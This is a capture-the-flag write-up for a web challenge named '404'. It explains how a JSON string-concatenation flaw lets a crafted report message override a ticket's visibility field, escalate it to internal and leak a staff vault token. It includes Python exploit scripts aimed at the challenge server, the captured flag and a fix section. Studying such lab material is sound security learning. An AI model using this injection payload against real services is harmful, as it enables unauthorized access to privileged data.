# web/404 — writeup

**Category:** web  
**Challenge:** 404  
**Service:** `http://34.100.195.217:8082`

## Flag

```text
Shaastra{th353_4r3_n0t_th3_p4g3s_y0u_4r3_l00k1ng_f0r}
```

## Application behavior

The homepage is itself a 404 page. It contains a report form that sends JSON to:

```text
POST /api/report
```

The request uses the team token in the `X-Team-Token` header:

```http
X-Team-Token: <team token>
Content-Type: application/json
```

The normal client sends a body like this:

```json
{"message":"hello"}
```

A normal response creates a public ticket:

```json
{
  "ok": true,
  "status": "received",
  "ticket": {
    "note": "hello",
    "reporter": "Flaggers United",
    "visibility": "public"
  }
}
```

The page source also reveals a staff triage interface at `/static/triage.js`. The staff interface uses a signed `X-Vault` token to access endpoints such as:

```text
GET  /api/vault/me
GET  /api/vault/snapshot
POST /api/vault/unhide
```

The goal is therefore to make the report become an internal ticket and obtain the vault token returned by the server.

## Vulnerability

The server constructs a JSON string by inserting the submitted message directly into the `note` field. It does not JSON-escape the message before parsing the resulting string.

A normal ticket is effectively built as:

```text
{"reporter":"Flaggers United","visibility":"public","note":"<message>"}
```

The message can terminate the note string and inject additional JSON fields. The following message changes the final `visibility` value to `internal`:

```text
x", "visibility":"internal", "note":"x
```

The resulting server-side JSON is equivalent to:

```json
{
  "reporter": "Flaggers United",
  "visibility": "public",
  "note": "x",
  "visibility": "internal",
  "note": "x"
}
```

When duplicate JSON keys are parsed, the later values win. The ticket is therefore classified as internal, and the response includes a staff vault token.

## Exploit script

```python
import requests

base = "http://34.100.195.217:8082"
team_token = "<team token>"

headers = {"X-Team-Token": team_token}
payload = {
    "message": 'x", "visibility":"internal", "note":"x'
}

r = requests.post(
    base + "/api/report",
    headers=headers,
    json=payload,
    timeout=10,
)
print(r.json())
```

The response contains a field like:

```json
{
  "staff": {
    "app": "/static/triage.js",
    "vault": "<signed vault token>"
  },
  "status": "escalated"
}
```

## Accessing the vault

Use the returned value as the `X-Vault` header together with the team token:

```python
vault = "<vault token returned by /api/report>"
headers = {
    "X-Team-Token": team_token,
    "X-Vault": vault,
}

r = requests.get(base + "/api/vault/me", headers=headers, timeout=10)
print(r.json())
```

The `/api/vault/me` response exposes the team’s own flag. In this instance, it also showed that self-unhide was available. Calling the unhide endpoint confirms the flag:

```python
r = requests.post(
    base + "/api/vault/unhide",
    headers=headers,
    json={},
    timeout=10,
)
print(r.json())
```

The endpoint returns:

```json
{
  "ok": true,
  "flag": "Shaastra{th353_4r3_n0t_th3_p4g3s_y0u_4r3_l00k1ng_f0r}"
}
```

## Fix

The server should construct JSON with a serializer rather than string concatenation. For example, it should create an object and call a JSON encoder. It should also reject duplicate keys if it parses untrusted JSON and should keep authorization state separate from user-controlled ticket fields.
